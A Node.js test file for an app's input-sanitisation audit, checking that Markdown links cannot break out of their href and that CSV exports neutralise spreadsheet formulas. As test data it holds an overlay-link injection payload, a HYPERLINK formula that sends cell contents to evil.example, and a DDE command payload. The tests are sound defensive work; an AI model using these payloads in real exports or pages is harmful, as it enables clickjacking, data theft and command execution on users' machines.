/* Untrusted text in the app's own renderers and exports (the input-sanitisation audit). Ids: ISA-01 … ISA-03.
   ISA-01 inline Markdown (task titles, comments): a [text](url) link holding "(https://" can't nest a second <a> inside its
          href and break out of the attribute (a synced title became a full-screen invisible link).
   ISA-02 CSV exports: a title starting with = + - @ (a spreadsheet formula) is written with a leading ', numbers are not.
   ISA-03 static: the database grid's CSV export has the same guard.
   Run: node test/input-safety.test.js */
"use strict";
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");
let n = 0; const ok = (c, m) => { n++; assert.ok(c, m); console.log("  ok - " + m); };
const read = f => fs.readFileSync(path.join(__dirname, "..", f), "utf8");

// mdInline from js/tasks/markdown-notes.js with the app's esc (js/core/core.js): the function alone, in a sandbox
const core = read("js/core/core.js"), md = read("js/tasks/markdown-notes.js");
const escSrc = core.match(/^const esc = .*$/m)[0];
const start = md.indexOf("function mdInline("), end = md.indexOf("\n}\n", start) + 2;
const ctx = {}; vm.createContext(ctx); vm.runInContext(escSrc + "\n" + md.slice(start, end) + "\nthis.mdInline = mdInline;", ctx);
const mdInline = ctx.mdInline;

/** The attributes of every element in html, by a strict scan: tag name and quoted attributes only. */
function tags(html) {
  const out = []; const re = /<([a-z]+)((?:\s+[a-z-]+="[^"<>]*")*)\s*>/g; let m;
  while ((m = re.exec(html))) out.push({ tag: m[1], attrs: m[2] });
  return out;
}

// ISA-01
const payload = "[x](https://evil.example/(https://x/style=position:fixed;inset:0;z-index:2147483647;opacity:0;)";
const h1 = mdInline(payload);
ok(!/href="[^"]*<a/.test(h1), "ISA-01 a link's href never contains a second <a>: " + h1);
ok((h1.match(/<a /g) || []).length === 1 && !/\sstyle=/.test(h1.replace(/href="[^"]*"/g, "")), "ISA-01 one link and no attribute outside its href");
const h2 = mdInline("see [docs](https://a.example/x_y_z) and https://b.example/p_q_r and *em*");
ok(h2.includes('<a href="https://a.example/x_y_z">docs</a>') && h2.includes('<a href="https://b.example/p_q_r">https://b.example/p_q_r</a>') && h2.includes("<em>em</em>"), "ISA-01 ordinary links, bare addresses (with _ in them) and emphasis still render: " + h2);
ok(tags(h2).every(t => t.tag === "a" || t.tag === "em"), "ISA-01 only <a> and <em> come out");
ok(!mdInline("\uE0010\uE001 [a](https://a.example/)").startsWith("<a"), "ISA-01 the placeholder mark can't be typed into the text");
ok(mdInline("See \u00020\u0002 soon") === "See \u00020\u0002 soon", "ISA-01 a caller's own \\u0002 marks pass through (js/core/ui-base.js [[task:…]] links)");

// ISA-02
const IMP = require("../js/io/importers.js");
const csv = IMP.toCSVText([["=HYPERLINK(\"https://evil.example/?d=\"&A2,\"Click\")", "+cmd|' /C calc'!A0", "=2+3", "@SUM(A1)", "\t=x", "-5", "3.5", "+1", "plain", "@home, @work/meetings", "- buy milk", "+ more"]]);
const cells = IMP.parseCSV(csv)[0];
ok(cells[0].startsWith("'=") && cells[1].startsWith("'+cmd") && cells[2] === "'=2+3" && cells[3] === "'@SUM(A1)" && cells[4] === "'\t=x", "ISA-02 formula-like cells get a leading ': " + JSON.stringify(cells.slice(0, 5)));
ok(cells[5] === "-5" && cells[6] === "3.5" && cells[7] === "+1" && cells[8] === "plain" && cells[9] === "@home, @work/meetings" && cells[10] === "- buy milk" && cells[11] === "+ more", "ISA-02 numbers, text, @context lists and '- item' titles are written as they are");
ok(IMP.parseCSV(IMP.toCSVText([["=1+1"]], ",", { raw: true }))[0][0] === "=1+1", "ISA-02 raw mode keeps the text exactly (Trellis's own round trip)");

// ISA-03
const grid = read("js/projects/database-ui.js");
const at = grid.indexOf('ACT["afd-csv"]');
ok(at > 0 && /Importers\.toCSVText\(/.test(grid.slice(at, at + 700)) && !/raw:\s*true/.test(grid.slice(at, at + 700)), "ISA-03 the grid view's CSV export uses the guarded CSV writer (ISA-02)");

console.log(`${n} checks passed`);
